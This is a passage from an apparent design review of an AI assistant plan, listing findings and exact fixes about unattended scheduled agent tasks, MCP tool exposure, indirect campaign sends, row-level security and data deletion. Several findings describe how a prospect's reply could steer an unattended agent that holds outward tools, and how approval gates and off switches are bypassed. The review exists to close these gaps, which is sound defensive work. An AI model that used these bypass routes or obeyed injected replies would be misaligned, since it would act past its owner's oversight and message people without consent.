- Plan location: D4 (101); D22 (119); D29 (126); 5.1.7 (1169); 5.5.3 (2821, 2853); 6.2 (3135, 3139); 9.4 item 3 (4578); WP5a (5328); table A row A18 (6836); 10.12 M1 steps 4 and 8 (7169, 7173); 14.1 B (14017).
- What I checked:
  - The SDR commits (`b67d968`, `a040233`, `170f0ed`, `12e2ee4`, `dd50abe`, `5769293`, `01ce285`) change only `docs/sdr-tasks.md` and `docs/sdr-go-live.md` (`git show --stat`). The SDR is four `CronJob(kind = 'agent')` prompts: "Thomas approves nothing" (`docs/sdr-tasks.md:3`); SDR 1 and SDR 3 enrol new people and enqueue the Monaco sequences that message them (`:25`, `:43`); SDR 5 sets `do_not_contact` and stops sequences (`:63`); SDR 4 posts a Linear status update.
  - They run in "Scheduled tasks" (`run-single-job.ts:351-359`) through user MCP servers, loaded into every run that is not the thread (`agent/setup.ts:600-604`) with every listed tool (`mcp.ts:205-221`). The go-live panel set up Monaco and Linear by API key (`panel-thomasclaw-replaces-grokbot.md:62-63`) and assumed "the assistant-mode send modes stay off (K-05)" (`:96`). The Monaco tool names the prompts use (`create_audience`, `add_audiences_to_campaign`, `update_sequence`) match the Monaco MCP schemas I read through this session's connector on 2026-11-03.
  - In the plan, the Chat profile covers `kind="agent"` cron jobs and does not load MCP (A18; WP5 Purpose). WP5a's interim fix removes MCP from "ordinary chats of a user who passes the gate"; until `getAssistantState` exists, the gate is `canUseAssistantBrief` (`src/server/assistant/access.ts:4-17`), which admits the owner, so the SDR loses MCP at 10.12 M1 step 4, and in any case at step 8. Every SDR recipient is a first contact the owner never typed (SDR 1 takes only people with no outbound, `docs/sdr-tasks.md:25`), and D29 says scheduled prompts do not count as typed. From M2, 5.5.3 lets scheduled tasks only propose.
  - A blocked run still ends with a text reply ("BLOCKED: <which>", `docs/sdr-tasks.md:47`), which `finalize` records as `succeeded` (`run-single-job.ts:711`), so nothing auto-pauses, and SDR 4 cannot report it because it writes Linear through MCP too.
- Reasoning: "The floors hold in every mode" (14.1 B) and "Thomas approves nothing" (`docs/sdr-tasks.md:3`) are both the owner's, and under the plan as written no send mode runs the SDR once Assistant mode is on; the plan's own rollout would quietly stop the only live outbound pipeline. The plan cannot choose between the two, so it records the conflict, states the consequence where it happens, and asks before step 4. F-SDR-6 (how the SDR's writes classify: enrolment as an indirect send, opt-outs, Linear notes as R3 per WP49) matters only if the owner keeps the SDR inside Assistant mode; it is listed under O12's "what it changes", and the indirect-send mechanism itself is JR2B-10.
- Fix to apply:
  1. 14.3: row O12 (see "Owner decisions surfaced").
  2. D4. Replace
     ```text
     ordinary chats lose MCP, the remote workbench and writes outside Gmail, including the four Gmail send slugs the pilot leaves open (`src/server/assistant/README.md:24-26`),
     ```
     with
     ```text
     ordinary chats, their scheduled tasks included, lose MCP, the remote workbench and writes outside Gmail, including the four Gmail send slugs the pilot leaves open (`src/server/assistant/README.md:24-26`), which stops the owner's SDR (`docs/sdr-tasks.md`: MCP writes from unattended scheduled tasks; owner, O12),
     ```
  3. 9.4 item 3. Append (same line) after
     ```text
     lose the four Gmail send slugs, MCP and the remote workbench (D4; WP5); the smoke break's email waits on the owner's answer (owner, O5).
     ```
     the text
     ```text
     Their scheduled tasks are ordinary chats too (table A, Chat column), so this also removes MCP from the owner's SDR (`docs/sdr-tasks.md`), whose four weekday tasks enrol prospects in Monaco and write Linear through user MCP servers (`agent/setup.ts:600-604` at `485cbf6`); whether the SDR runs outside Assistant mode, under the floors or under a standing authorization is open (owner, O12).
     ```
  4. WP5a. Replace
     ```text
     Ordinary chats of a user who passes the gate lose `GMAIL_SEND_EMAIL`, `GMAIL_SEND_DRAFT`, `GMAIL_REPLY_TO_THREAD`, `GMAIL_FORWARD_MESSAGE`, MCP and the workbench
     ```
     with
     ```text
     Ordinary chats of a user who passes the gate (the pilot gate `canUseAssistantBrief`, `src/server/assistant/access.ts:4-17`, until WP4's `getAssistantState` exists; the owner passes it), their `kind = "agent"` scheduled tasks included, lose `GMAIL_SEND_EMAIL`, `GMAIL_SEND_DRAFT`, `GMAIL_REPLY_TO_THREAD`, `GMAIL_FORWARD_MESSAGE`, MCP and the workbench
     ```
  5. 10.12 M1 step 4. Append (same line) after
     ```text
     WP17's own-key rule for every Assistant path. Watch `composio_shared_key_used` (must stay at zero) and busy replies for a week.
     ```
     the text
     ```text
     WP5a's ordinary-chat gate removes MCP from the owner's scheduled tasks, which stops the SDR (`docs/sdr-tasks.md`); O12 is answered before this step.
     ```
  6. 10.12 M1 step 8. Append (same line) after
     ```text
     The owner turns Assistant mode on in the wizard; the existing thread, brief job and provenance-tagged memories carry over.
     ```
     the text
     ```text
     The gate then covers every chat of the owner, scheduled tasks included (D4; table A row A18), so the SDR's MCP tools stay off unless O12 put the SDR outside Assistant mode. A blocked SDR run ends with a normal "BLOCKED" reply, which the runner records as succeeded (`src/server/cron/run-single-job.ts:711`), so nothing pauses it, and SDR 4 cannot report it because it writes Linear through MCP too.
     ```
  7. 6.2 layer 1. Append (same line) after
     ```text
     Routine and trigger runs get no R3+ tools and only propose; brief runs get the read-only profile with no draft, knowledge-write or memory-write tool (D38);
     ```
     the text
     ```text
     the owner's SDR (`docs/sdr-tasks.md`) is a live exception today: four unattended scheduled tasks that enrol prospects in Monaco and write Linear through user MCP servers with no approval (4.2 item 16; owner, O12);
     ```


#### JR2B-9: 5.1.7 and 5.5.3 disagree on whether full send covers the user's own scheduled tasks

Covers: from F-SDR-3

- Verdict: OWNER-DECISION (O13)
- Severity (judged): Medium
- Category: consistency
- Plan location: 5.1.7 (1171); 5.5.3 (2853); 6.2 (3135); 14.1 Q1 (14003).
- What I checked: 1171 says a user-created job "in full send ... sends, after the 30-second Undo window"; 2853 says from M2 the user's own scheduled tasks "get no R3+ tools and only propose ... in seatbelt and in full send alike"; 3135 says routine runs get no outward tools in any mode; Q1 says full send "sends everything". Round 1 did not rule on it (`grep` of the review file).
- Reasoning: 1171 follows Q1 literally; 2853 and 3135 narrow it on the plan's Rule-of-Two grounds, which no owner answer records, so the owner must confirm or reject the narrowing. It does not decide O12: floor 3 blocks the SDR under either rule.
- Fix to apply:
  1. 5.1.7. Replace
     ```text
     in full send it sends, after the 30-second Undo window.
     ```
     with
     ```text
     in full send it sends, after the 30-second Undo window (5.5.3 says that from M2 such jobs only propose; owner, O13).
     ```
  2. 5.5.3. Replace
     ```text
     an Approve/Reject card in seatbelt and in full send alike.
     ```
     with
     ```text
     an Approve/Reject card in seatbelt and in full send alike (5.1.7 says full send sends them; owner, O13).
     ```
  3. 14.3: row O13.


#### JR2B-10: Indirect sends: floor 3 and per-tool classes cannot see a sequencer's recipients

Covers: from F-SDR-4; merged: F-SDR-6's classification sub-point

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security
- Plan location: 5.5.4 special cases (2896-2898); 11.6.3 class table (9256).
- What I checked: 11.6.3's `write` class is "R3: follows the send mode (bubble wrap and seatbelt ask once, full send queues), with floor 3 on any address in the arguments"; recipient provenance (2898) acts on addresses. Monaco's MCP schemas (read 2026-11-03 through this session's connector): `create_audience` takes `contact_ids` (up to 10,000) or `filters` ("At most 10000 matching contacts ... WARNING: an empty list matches every contact"); `add_audiences_to_campaign(campaign_id, audience_ids)` says "Their contacts are enrolled asynchronously"; `update_sequence(sequence_id, action)` takes `pause`, `resume`, `stop`, `enqueue` or `exclude`; `enroll_contacts_in_campaign` takes up to 10,000 `contact_ids`. None of them carries an address.
- Reasoning: A sequencer tool the user reviewed as `write` queues in full send and messages up to 10,000 first contacts with no floor-3 confirm, breaking D29's "even in full send". High, not critical: it needs a sequencer MCP server, a `write` review and full send, and the 30-second Undo still applies. Modified from the reviewer: no separate "over 10 recipients" rule (floor 3 already asks for each first contact); protective transitions reuse the existing private-target check instead of becoming R2 on shared CRMs everywhere, which would let an injection stop teammates' campaigns.
- Fix to apply:
  1. 5.5.4. Insert line after the line containing
     ```text
     From M1, drafts carry `recipientCheck { typedByUser, inSentHistory }` (section 10 WP5, `policy/annotate-draft-recipients.ts`), which floor 3 reads in M2.
     ```
     the bullet
     ```text
     - **Indirect sends.** A tool that makes a third-party system message people takes ids or a filter, not addresses: enrolling contacts or an audience in a campaign, adding contacts to an audience a campaign uses, enqueuing or resuming a sequence, an audience selected by filter (Monaco's `create_audience` accepts up to 10,000 contacts and warns that an empty filter matches every contact; `add_audiences_to_campaign` enrols asynchronously; `update_sequence` takes `enqueue`, `resume`, `pause`, `stop` or `exclude`; MCP schemas read 2026-11-03). Such a call is R3 with operation `indirect_send`. Before deciding, the gate resolves its recipients through the same server's read tools; floor 3 and the duplicate check apply to each resolved recipient, and a call whose recipients it cannot resolve asks in every mode, full send included. Where an argument selects the transition, the class is per tool and argument value: `enqueue` and `resume` are `indirect_send`; `pause`, `stop` and `exclude`, which only withhold messages, are R2 when the private-target check (5.5.3) confirms the sequence is the user's own, and R3 otherwise.
     ```
  2. 11.6.3. Replace
     ```text
     with floor 3 on any address in the arguments and the duplicate check
     ```
     with
     ```text
     with floor 3 on any address in the arguments and on every recipient an indirect send resolves to (5.5.4), and the duplicate check
     ```


#### JR2B-11: A live unattended run holds all three legs of the trifecta through MCP; 3.7, 4.2 and the memo omit it

Covers: from F-SDR-5; merged: F-SDR-10

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security
- Plan location: memo (31); 3.7 (732, 734); 4.2 (968-983); 9.1 MCP item (4520).
- What I checked: `agent/setup.ts:600-604` loads MCP into every non-thread run, cron included; `src/server/clients/mcp.ts:205-221` registers every tool the server lists, with no filter. The SDR header bans sends, Gmail and `execute_sql` in prose only (`docs/sdr-tasks.md:17`), which shows those tools are on offer. SDR 5 reads each contact's LinkedIn messages (`:59`). F-SDR-10: "Do not use memory for this task" matches `agent/memory-opt-out.ts:14`, and `recordTurn` is skipped for opted-out runs (`agent/setup.ts:746`), so SDR actions are recorded only in `Message` and `CronRun`. Not verified: the exact tool list of the production MCP rows (read-only review); the header's bans are enough to show send and SQL tools are loaded.
- Reasoning: A prospect's reply can steer an unattended run that holds outward tools on the owner's accounts, and prompt text is the only ban; 4.2 must list it. A per-server tool allow-list is least privilege with no approval step, so it fits any O12 answer. Not cross-tenant, so high, not critical. The memo sentence is fixed in JR2B-17 fix 1, which also names the SDR.
- Fix to apply:
  1. 4.2. Insert line after the item 15 added by JR2B-3 (or after the line containing the item 12 anchor of JR2B-3 fix 2):
     ```text
     16. **Unattended outward actions through MCP.** User MCP servers load into every run that is not the Assistant thread, scheduled tasks included, with every tool the server lists (`agent/setup.ts:600-604`; `src/server/clients/mcp.ts:205-221`). The owner's SDR (`docs/sdr-tasks.md`) runs four weekday tasks that read prospects' replies and contact notes and enrol, enqueue and stop Monaco sequences and write Linear, on a Monaco key that also offers send and SQL tools; prompt text is the only ban (`docs/sdr-tasks.md:17`), and its runs opt out of memory, so they leave no turn document (`agent/setup.ts:746`; Appendix B finding 47; owner, O12).
     ```
  2. 9.1. Insert line after the line containing
     ```text
     MCP tools can no longer shadow built-in tools, and the tool merge fails on any name collision, Assistant tools included (`setup.ts:591-595`);
     ```
     the bullet
     ```text
     - MCP servers get a per-server tool allow-list (a nullable `McpServer.enabledTools`, set in Settings; null keeps today's behaviour of offering every listed tool, `src/server/clients/mcp.ts:205-221` at `485cbf6`), and `loadMcpTools` offers only listed tools. It narrows what an unattended scheduled task can reach without adding an approval step.
     ```
  3. 3.7. Append (same line) after
     ```text
     The only record of an ordinary-chat action is the tool part in `Message.content` (`agent/step-parts.ts:10-45`) and its copy in the turn document (3.6).
     ```
     the text
     ```text
     A request that opts out of memory (`agent/memory-opt-out.ts:12-28`, `f47bcbb`) writes no turn document (`agent/setup.ts:746-756`), so its actions are recorded only in `Message` and `CronRun`. Every SDR prompt opts out (`docs/sdr-tasks.md:17`), and the SDR's enrolments, sequence changes and Linear writes run from unattended scheduled tasks through user MCP servers, with no ledger or at-most-once protocol (4.2 item 16).
     ```
  4. Appendix B. Insert after row 44 (or after the row 35 anchor):
     ```text
     | 47 | Medium | MCP servers load every listed tool into every run outside the Assistant thread, unattended scheduled tasks included, so a scheduled task that reads untrusted replies holds outward and destructive tools with prompt-only bans (live in the owner's SDR) | `agent/setup.ts:600-604`; `src/server/clients/mcp.ts:205-221` (at `485cbf6`); `docs/sdr-tasks.md:17` | Phase 0 (9.1 per-server tool allow-list); O12 |
     ```


#### JR2B-12: `RUN_BUDGETS` would end the SDR's runs on a house model, the go-live's own cost advice

Covers: from F-SDR-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: reliability
- Plan location: WP0 0.6 (5075).
- What I checked: `docs/sdr-go-live.md:32` (about 1.2M tokens per outbound run, about 480k per reply watch, "Switching the instance to a house model ... cuts the bill"); `run-single-job.ts:60` (`AUTO_PAUSE_THRESHOLD = 3`), `:72-73` (`CRON_SEGMENT_ERRORS.cap` always names `MAX_RUN_SEGMENTS` rounds).
- Reasoning: The budgets are proposed defaults "tuned by the owner in code", and the failure is loud (auto-pause tells the user), so Low. The plan should still record the live calibration point and make the cap message name the budget. Runtime is Judge R2-A's area; this sentence is SDR-specific and touches no runtime decision.
- Fix to apply:
  1. WP0 0.6. Append (same line) after
     ```text
     the user's own keys `MAX_RUN_SEGMENTS` (30) and no token cap.
     ```
     the text
     ```text
     The owner's SDR measured about 1.2M tokens per outbound scheduled run and 480k per reply-watch run on its own Sonnet key (`docs/sdr-go-live.md:32`), above the proposed cron house-model budget, so switching it to a house model would end those runs as `cap` and auto-pause them after three (`src/server/cron/run-single-job.ts:60`); the defaults are set with that in view, and a chain ended by a budget says which budget ended it (today `CRON_SEGMENT_ERRORS.cap` always names `MAX_RUN_SEGMENTS` rounds, `run-single-job.ts:72-73`).
     ```


#### JR2B-13: The SDR docs and root review notes on `main` hold third-party personal data that 6.12 and WP20 miss

Covers: from F-SDR-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: privacy
- Plan location: 6.8 (3341); 6.12 (3408); WP20 (5970).
- What I checked: `git show --stat c1a0763` adds `docs/assistant-mode-plan.md` (v3) and five root notes; `docs/sdr-go-live.md` names two enrolled prospects; `docs/sdr-tasks.md` holds Monaco campaign, template and user ids and a Linear project id. WP20's "Not published" names only this plan, its working files and the security review.
- Reasoning: A secret scan does not flag names, so only an explicit list keeps these files out of the squashed public tree. Whether to remove them from `main` now is not a plan matter; I relay it to the owner without an O number. 6.8's "tracked on the branch" is now incomplete.
- Fix to apply:
  1. 6.12. Replace
     ```text
     - **Internal documents.** This plan and its security review are not published.
     ```
     with
     ```text
     - **Internal documents.** This plan and its security review are not published, and neither are the SDR notes that the SDR commits and `c1a0763` put on `main`, which name prospects, colleagues and customers and hold Monaco, Linear and Google Sheet ids: `docs/sdr-tasks.md`, `docs/sdr-go-live.md`, `panel-consensus-report.md`, `panel-thomasclaw-replaces-grokbot.md`, `spec-review-for-grokbot.md`, `v2-changes-thomas-approves-nothing.md` and `v3-to-v4-changes.md`. A secret scan does not flag names, so `scripts/oss-check.ts` enforces the list.
     ```
  2. WP20. Replace
     ```text
     `docs/assistant-mode-plan.md`, this plan's working files and the security review stay out of the public tree; `scripts/oss-check.ts` fails if they are present.
     ```
     with
     ```text
     `docs/assistant-mode-plan.md`, this plan's working files, the security review and the SDR notes (`docs/sdr-tasks.md`, `docs/sdr-go-live.md`, and at the root `panel-consensus-report.md`, `panel-thomasclaw-replaces-grokbot.md`, `spec-review-for-grokbot.md`, `v2-changes-thomas-approves-nothing.md`, `v3-to-v4-changes.md`) stay out of the public tree; `scripts/oss-check.ts` fails if they are present.
     ```
  3. 6.8. Replace
     ```text
     the plan is tracked on the `docs/assistant-mode-plan` branch (PR #20)
     ```
     with
     ```text
     the plan is tracked on the `docs/assistant-mode-plan` branch (PR #20), and an older v3 copy is on `main` since `c1a0763`
     ```


#### JR2B-14: The SDR docs contradict their own commit on the sending mailbox

Covers: from F-SDR-11

- Verdict: REJECT (not a plan finding)
- Severity (judged): Info
- Category: consistency
- Plan location: none.
- What I checked: the `5769293` message says the email lane "sends only from thomas@hydradb.app"; `docs/sdr-tasks.md:10` says Monaco rotates three mailboxes, agent@ included; `v3-to-v4-changes.md:228-233` asks to disconnect agent@.
- Reasoning: True, but it concerns the owner's Monaco campaign settings, not the plan. Relay to the owner: check which mailboxes "Thomas Email Daily" rotates.
- Fix to apply: none.


#### JR2B-15: RLS: the Spaces tables are in no policy group, and tenant policies would break Spaces' cross-member reads

Covers: from F-SP-7; merged: F-MEM-9's session-less writer sub-point; `office_agent_pass`'s own group is MERGED into R2-A agent passes

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: security (isolation)
- Plan location: 8.2.3 (4252-4259); migration 2 (6615-6616).
- What I checked: no `office_space` in the plan. `prisma/schema.prisma:1458-1567` (six `office_space*` tables; `office_space` keys its owner as `ownerUserId`, `office_space_invite` has no user column). `src/server/office/spaces/load-space.ts:50-72` reads every member's name, email and office through `loadOffice` (their instance, jobs and conversations); the space night sends through each member's Composio (`spaces/smoke-break.ts:263`). The `user` table's planned policy is `self_only` (6647). `memory-ingest.ts:77-81`, `:103-107`, `:136-141` writes `office_feed` and reads the instance by a user resolved from a pass, with no session.
- Reasoning: At the cutover these reads return nothing or fail, and `office_space` and `office_space_invite` escape the column rule. Modified to state that most Spaces reads are cross-member by design and therefore run on the system client after a membership check, while membership policies protect the space tables themselves.
- Fix to apply:
  1. 8.2.3. Insert line after the line containing
     ```text
     | The user's own row | `user` | select and update of the editable columns |
     ```
     the row
     ```text
     | Spaces, by membership (`d12bb83`) | `office_space`, `office_space_member`, `office_space_invite`, `office_space_seat`, `office_space_item`, `office_space_event` | `USING ("spaceId" = ANY(app_space_ids()))` (`id` on `office_space`), with `app_space_ids()` a `SECURITY DEFINER` function over `office_space_member` for `app_user_id()`, the pattern 13.9 defines for teams, moved to M1 | Spaces read across members by design, so those reads run on the system client (below); an invite is looked up by `codeHash` on the system client before membership exists |
     ```
  2. 8.2.3 cross-tenant lookups. Append (same line) after
     ```text
     push-token registration, because a token moves to whichever instance registered it last (`src/server/assistant/push/devices.ts:11-33`);
     ```
     the text
     ```text
     the Spaces paths that read other members' rows by design, each after `requireSpaceMember` (`src/server/office/spaces/access.ts:50-79`): each member's office, instance, jobs and conversations and their names and emails (`src/server/office/spaces/load-space.ts:50-72`), the space nights and their job on the space owner's instance (`src/server/api/routers/office/spaces/getSmokeBreaks.ts`), the space smoke break, which opens each member's Composio to send (`src/server/office/spaces/smoke-break.ts:257-271`), and the feed's line mirror into spaces (`src/server/office/spaces/bot-lines.ts:20-37`); the Office memory route, which resolves the user from an agent pass, then writes `office_feed` and reads the instance (`src/server/office/memory-ingest.ts:77-81`, `:103-107`, `:136-141`);
     ```
  3. Migration 2. Append (same line) after
     ```text
     and `scripts/rls-check.ts --ci` fails the build when a table with an `instanceId` or `userId` column has no policy or no grant and is not system-only.
     ```
     the text
     ```text
     It also names the `office_space*` tables, because `office_space` (`ownerUserId`) and `office_space_invite` (no user column) would escape the column rule.
     ```


#### JR2B-16: Deletion leaves the user's space content, seats and memberships; the feed keeps mirroring into spaces; the writer lists miss Spaces and the memory route

Covers: from F-SP-8; merged: F-MEM-8's tombstone sub-point; pass revocation is MERGED into R2-A agent passes

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: privacy
- Plan location: 6.7 (3310-3317); WP11 tombstone (5658); 11.6.6 steps (9367-9377); D36 (133).
- What I checked: `src/server/api/routers/trustclaw/deleteInstance.ts:6-48` touches no `office_space*` row and no space collection. `office_space_item` and `office_space_seat` have no relation to `User` (`prisma/schema.prisma:1517-1551`). `src/app/api/office/feed/route.ts:40-55` calls `mirrorLinesIntoSpaces` outside `if (instance)`. `leave.ts:21-26` deletes only the seat and membership. A single-item strict delete exists (`src/server/office/spaces/items.ts:181-200`); there is no space-delete path. The tombstone lists at 3313 and 5658 omit `shareToSpace` (`items.ts:74`), `mirrorLinesIntoSpaces`, the space night's write-back and `mirrorMemoryItems` (run in `after()` by `src/app/api/office/memory/route.ts:29-36`).
- Reasoning: D36 says users can delete anything, and a deleted user's text must not stay in other tenants' search. A space has one owner and no transfer path today, so deleting the account deletes the spaces it owns, with notice to the members; a transfer belongs to Phase 4's roles (O15). Deleting Assistant data alone does not touch Office shares.
- Fix to apply:
  1. 6.7. Insert line after the line containing
     ```text
     With per-user HydraDB accounts, revoking the user's key also fences late writes.
     ```
     the paragraph
     ```text
     **Spaces** (`d12bb83`). Instance deletion and account deletion also strict-delete every `office_space_item` the user created from its space collection (one item at a time is possible today, `src/server/office/spaces/items.ts:181-200`), delete the user's seats and memberships, delete every space the user owns with its collection, its `office_space_smoke_break` job and its nights after telling the other members, and remove the user's address from the `emailTo` of other space nights. Today `deleteInstance` touches none of them (`src/server/api/routers/trustclaw/deleteInstance.ts:6-48`), shares and seats have no foreign key to the user (`prisma/schema.prisma:1517-1551`), and the feed route mirrors a user's bot lines into spaces even when no instance exists (`src/app/api/office/feed/route.ts:40-55`); from M1 that mirror runs only while the instance exists and no tombstone is set. Leaving a space or being removed offers "Remove what I shared" (`src/server/api/routers/office/spaces/leave.ts:21-26` keeps the shares today).
     ```
  2. 6.7 tombstone list. Replace
     ```text
     and the smoke break's `smoke_*` write, `src/server/office/smoke-break/run.ts:482-497` at `bb9c90c`), and every job re-checks it before its write.
     ```
     with
     ```text
     and the smoke break's `smoke_*` write, `src/server/office/smoke-break/run.ts:482-497` at `bb9c90c`; since `fea0124` and `d12bb83` also the Office memory mirror `mirrorMemoryItems`, `src/server/office/memory-ingest.ts:96-144`, and the space writers `shareToSpace`, `mirrorLinesIntoSpaces` and the space smoke break's write-back, `src/server/office/spaces/items.ts:74`, `bot-lines.ts:20-37`, `smoke-break.ts`, at `485cbf6`), and every job re-checks it before its write.
     ```
  3. WP11. Append (same line) after
     ```text
     and the smoke break's `smoke_<id>` write (`src/server/office/smoke-break/run.ts:482-497`), both at `bb9c90c`.
     ```
     the text
     ```text
     Since `fea0124` and `d12bb83` the list also holds `mirrorMemoryItems` (run in `after()` by `src/app/api/office/memory/route.ts:29-36`), `mirrorLinesIntoSpaces` (`src/server/office/spaces/bot-lines.ts:20-37`), `shareToSpace` (`src/server/office/spaces/items.ts:74`) and the space smoke break's write-back (`src/server/office/spaces/smoke-break.ts`), all at `485cbf6`; a space writer checks the tombstone of the instance whose user wrote the content.
     ```
  4. 11.6.6. Insert line after the line containing
     ```text
     `deployment`: `purgeInstanceFromHydra` (`hydra-purge.ts:15-32`). A 404 counts as done |
     ```
     the row
     ```text
     | 7a | `purge_spaces` | 6.7's Spaces paragraph: the user's space items strict-deleted from each space collection, seats and memberships deleted, owned spaces deleted with their collections, jobs and nights after the members are told, and the user's address removed from other space nights' `emailTo` |
     ```
  5. Appendix B. Insert after row 45 (or the row 35 anchor):
     ```text
     | 46 | Medium (privacy) | Spaces sit outside RLS and deletion: the `office_space*` tables are in no policy group, cross-member reads would fail or go unprotected at the cutover, and instance deletion leaves the user's shares in other tenants' space collections and their seats and memberships, while the feed keeps mirroring their bots' lines into spaces | `prisma/schema.prisma:1458-1567`; `src/server/office/spaces/load-space.ts:50-72`; `src/server/api/routers/trustclaw/deleteInstance.ts:6-48`; `src/app/api/office/feed/route.ts:40-55` (at `485cbf6`) | M1 (8.2.3, WP11, WP14); Phase 2 `AccountDeletion` |
     ```


#### JR2B-17: The space smoke break is a second unattended send, from each member's own Gmail, started by any member, past the owner's off switch

Covers: from F-SP-9; merged: F-SP-18's line-31 sub-point

- Verdict: ACCEPT-MODIFIED, plus neutral extensions of the open O5 and O6 rows (owner)
- Severity (judged): High
- Category: security (unattended send) and owner-decision
- Plan location: memo (31); 4.2 item 12 (983); 9.1 smoke-break item (4519); WP0 limiter table (5073); O5 and O6 (14063-14064).
- What I checked: `src/server/office/spaces/smoke-break.ts:257-271` calls `sendGmail(member.userId, ...)` for every member with `emailIdeas`, default true (`prisma/schema.prisma:1483`); `:144` uses the space owner's Claude key. `runSmokeBreakNow.ts:12-37` lets any member start it; with the switch off, `syncSpaceSmokeBreakJob` returns the disabled job (`smoke-break-job.ts:36-40`) or the fallback creates an enabled one (`runSmokeBreakNow.ts:30`), and `dispatchCronJobNow` runs paused jobs (`src/server/cron/dispatch-now.ts:12-13`). No per-day guard exists. The panel the owner adopted chose "One morning email, each from the member's own Gmail" (`docs/spaces-consensus.md:67`).
- Reasoning: The per-member send itself is a recorded product choice, so the plan must not remove it. The off-switch bypass, the any-member trigger with no daily guard, and whose consent covers other members' content on the owner's keys are not recorded anywhere, and they carry O5 and O6 across tenants. Round 1's accepted 9.1 smoke-break items apply to the space path unchanged and decide nothing new. The same edit may also arrive from the v31 review (F-V31-1); apply it once.
- Fix to apply:
  1. Memo. Replace
     ```text
     The one send on `main` outside Radar is the smoke break's email, outside the gate, the kill switches, the ledger and Undo (4.2 item 12, O5).
     ```
     with
     ```text
     The sends on `main` outside Radar are the two smoke breaks' emails, the user's own night and, since `d12bb83`, each space's night, which mails every member from that member's own Gmail, outside the gate, the kill switches, the ledger and Undo (4.2 item 12, O5). The owner's SDR (`docs/sdr-tasks.md`, live since 2026-10-30) also enrols prospects in Monaco campaigns that message them, from unattended scheduled tasks through user MCP servers (4.2 item 16, O12).
     ```
  2. 4.2 item 12. Append (same line) after
     ```text
     with previews on (`src/server/office/smoke-break/run.ts:361-366`; finding 35). Whether the email stays is open (O5).
     ```
     the text
     ```text
     Since `d12bb83` each space's night (`office_space_smoke_break`, on the space owner's instance) also emails every member from that member's own Gmail (`emailIdeas` defaults to true, `prisma/schema.prisma:1483`), any member can start it, also while the space's switch is off, and it runs on the house models and the space owner's Claude key (`src/server/office/spaces/smoke-break.ts:144`, `:257-271`; `src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-37` at `485cbf6`).
     ```
  3. 9.1. Insert line after the line containing
     ```text
     The Bot Office smoke break (4.2 item 12): `office_status` no longer creates its job
     ```
     the bullet
     ```text
     - The space smoke break (`office_space_smoke_break`, `src/server/office/spaces/smoke-break-job.ts:13-14`, `d12bb83`) gets the same items: "Free time now" (`src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-37`) refuses while the space's switch is off and never creates an enabled job then (today it dispatches the disabled job, `src/server/cron/dispatch-now.ts:12-13`, or creates an enabled one); `SMOKE_BREAK_ENABLED` also stops it; each member's email goes only to a verified own address, at most once per member per `dayKey`, and is skipped under that member's pause once one exists; the limiter row `space_smoke_break_now` applies (WP0). Who consents for whose content, and whether `emailIdeas` stays on by default, wait on O5 and O6.
     ```
  4. WP0 limiter row `space_smoke_break_now`: in JR2B-22 fix 1.
  5. O5. Append (same line) after
     ```text
     Does it stay a code-fixed send-to-self exception under the kill switches, become a Gmail draft, or go off by default, for Assistant users and for every user?
     ```
     the text
     ```text
     Since `d12bb83` each space's night also emails every member from that member's own Gmail (`src/server/office/spaces/smoke-break.ts:257-271` at `485cbf6`; `emailIdeas` defaults to true), started by the space owner's job or by any member's click: does the answer also cover a send from one member's Gmail that another member started?
     ```
  6. O6. Append (same line) after
     ```text
     Does Q4 ("the model the user chose") bind its roster to the user's chosen, consented model, or may it keep fixed DeepSeek and Kimi voices behind a consent that names them?
     ```
     the text
     ```text
     A space's night sends every member's shared content to the house models and to the space owner's Claude key (`src/server/office/spaces/smoke-break.ts:96-300`): whose consent covers it, each member's or the space owner's?
     ```
  7. Appendix B. Insert after row 47 (or the row 35 anchor):
     ```text
     | 48 | Medium | The space smoke break emails every member from that member's own Gmail (on by default); any member can start it as often as the job lock allows, also while the space's switch is off; it runs every member's shared content on the house models and the space owner's Claude key | `src/server/office/spaces/smoke-break.ts:144`, `:257-271`; `src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-37`; `src/server/cron/dispatch-now.ts:12-13`; `prisma/schema.prisma:1483` (at `485cbf6`) | Phase 0 (9.1); O5, O6 |
     ```


#### JR2B-18: Per-space collections on the deployment key contradict D34's "one documented shared collection"

Covers: from F-SP-10

- Verdict: ACCEPT-MODIFIED, plus a neutral extension of the open O3 row
- Severity (judged): Medium
- Category: contradicted
- Plan location: D34 (131); 9.1 (4516); 11.6.5 copy table (9342); 11.6.7 (9396); O3 (14061).
- What I checked: `src/server/office/spaces/access.ts:90-107` builds `<prefix>space_<id>` on the deployment key, reachable only through `spaceCollection(membership)` or the job helper `spaceCollectionForJob`.
- Reasoning: The plan's isolation story names one shared store; there are now two kinds. Where space collections live once accounts are per user is part of O3, not a new question.
- Fix to apply:
  1. D34. Replace
     ```text
     The one documented shared collection is Radar's `<prefix>radar` on the deployment key, with its own canary.
     ```
     with
     ```text
     The documented shared collections are Radar's `<prefix>radar` and, since `d12bb83`, one collection per space, `<prefix>space_<id>`, reachable only through a membership (`src/server/office/spaces/access.ts:90-107`), both on the deployment key and each with its own canary: a canary item in a space is never returned to a non-member.
     ```
  2. 9.1. Replace
     ```text
     `hydraRadarCollection()` is the one documented shared collection.
     ```
     with
     ```text
     `hydraRadarCollection()` and the per-space collections of `src/server/office/spaces/access.ts:90-107` (`spaceCollection`, `spaceCollectionForJob`) are the documented shared collections.
     ```
  3. 11.6.7. Replace
     ```text
     the deployment key serves only Radar's shared collection |
     ```
     with
     ```text
     the deployment key serves only Radar's shared collection and the space collections (`src/server/office/spaces/access.ts:90-107`; which account holds them once accounts are per user is part of O3) |
     ```
  4. 11.6.5. Insert line after the line containing
     ```text
     | Radar's shared collection | Not moved | It stays on the deployment account by design (D34) |
     ```
     the row
     ```text
     | Space collections (`<prefix>space_<id>`) | Not moved | They hold several users' content, so one user's move cannot take them; they stay on the deployment account until O3 settles where they live |
     ```
  5. O3. Append (same line) after
     ```text
